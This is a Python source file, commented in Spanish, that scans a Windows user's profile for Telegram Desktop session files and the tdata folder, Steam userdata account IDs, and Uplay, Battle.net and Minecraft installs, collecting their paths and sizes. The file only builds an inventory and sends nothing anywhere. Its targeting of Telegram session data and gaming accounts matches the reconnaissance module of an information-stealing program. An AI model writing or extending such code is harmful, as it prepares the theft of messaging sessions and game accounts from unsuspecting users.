import os
import shutil
from pathlib import Path

def get_telegram_sessions():
    """Extraer información de sesiones de Telegram"""
    telegram_info = {
        "desktop_found": False,
        "mobile_found": False,
        "sessions": []
    }
    
    user_home = str(Path.home())
    
    # Ruta de Telegram Desktop
    telegram_desktop_path = os.path.join(user_home, "AppData", "Roaming", "Telegram Desktop")
    if os.path.exists(telegram_desktop_path):
        telegram_info["desktop_found"] = True
        telegram_info["desktop_path"] = telegram_desktop_path
        
        # Buscar archivos de sesión
        try:
            for file in os.listdir(telegram_desktop_path):
                if file.endswith(".tdata") or file.endswith(".dat"):
                    file_path = os.path.join(telegram_desktop_path, file)
                    telegram_info["sessions"].append({
                        "file": file,
                        "size": os.path.getsize(file_path),
                        "path": file_path
                    })
        except:
            pass
    
    # Ruta alternativa de cache
    telegram_cache = os.path.join(telegram_desktop_path, "tdata")
    if os.path.exists(telegram_cache):
        try:
            size = sum(os.path.getsize(os.path.join(dirpath, filename))
                      for dirpath, dirnames, filenames in os.walk(telegram_cache)
                      for filename in filenames)
            telegram_info["sessions"].append({
                "type": "cache_tdata",
                "size": size,
                "path": telegram_cache
            })
        except:
            pass
    
    return telegram_info

def get_steam_info():
    """Extraer información de Steam"""
    steam_info = {
        "installed": False,
        "games": []
    }
    
    user_home = str(Path.home())
    steam_paths = [
        "C:\\Program Files\\Steam",
        "C:\\Program Files (x86)\\Steam",
        os.path.join(user_home, "AppData", "Local", "Steam")
    ]
    
    for steam_path in steam_paths:
        if os.path.exists(steam_path):
            steam_info["installed"] = True
            steam_info["path"] = steam_path
            
            # Buscar manifiestos de juegos
            userdata_path = os.path.join(steam_path, "userdata")
            if os.path.exists(userdata_path):
                try:
                    for user_folder in os.listdir(userdata_path):
                        manifest_path = os.path.join(userdata_path, user_folder, "config", "shortcuts.vdf")
                        if os.path.exists(manifest_path):
                            steam_info["user_id"] = user_folder
                            steam_info["found_manifests"] = True
                except:
                    pass
            break
    
    return steam_info

def get_gaming_info():
    """Obtener información de juegos y plataformas de gaming"""
    gaming = {
        "steam": get_steam_info(),
        "uplay": check_uplay(),
        "battlenet": check_battlenet(),
        "minecraft": check_minecraft()
    }
    return gaming

def check_uplay():
    """Verificar Uplay/Ubisoft Connect"""
    try:
        uplay_paths = [
            "C:\\Program Files\\Ubisoft\\Ubisoft Game Launcher",
            "C:\\Program Files (x86)\\Ubisoft\\Ubisoft Game Launcher"
        ]
        for path in uplay_paths:
            if os.path.exists(path):
                return {"installed": True, "path": path}
        return {"installed": False}
    except:
        return {"installed": False}

def check_battlenet():
    """Verificar Battle.Net"""
    try:
        battlenet_path = "C:\\Program Files (x86)\\Battle.net"
        if os.path.exists(battlenet_path):
            return {"installed": True, "path": battlenet_path}
        return {"installed": False}
    except:
        return {"installed": False}

def check_minecraft():
    """Verificar Minecraft"""
    try:
        user_home = str(Path.home())
        minecraft_path = os.path.join(user_home, "AppData", "Roaming", ".minecraft")
        if os.path.exists(minecraft_path):
            return {"installed": True, "path": minecraft_path}
        return {"installed": False}
    except:
        return {"installed": False}
